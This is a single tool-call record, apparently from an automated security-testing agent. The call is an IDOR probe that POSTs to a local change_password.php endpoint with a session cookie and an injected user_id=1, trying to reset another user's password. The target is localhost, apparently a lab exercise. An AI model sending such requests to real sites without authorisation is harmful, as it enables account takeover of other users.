# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察是否成功越权修改user_id=1密码或揭示参数schema","directly_call_identifier":"post_idor_probe_user_id","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: PHPSESSID=05hfu50a6db14d8dtva2ribfcv","method":"POST","post-params":"old_password=TestPass123456\u0026new_password=IDORtest123\u0026user_id=1","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32857/api/change_password.php"},"identifier":"post_idor_probe_user_id","next_movements":[],"server_name":""}
```

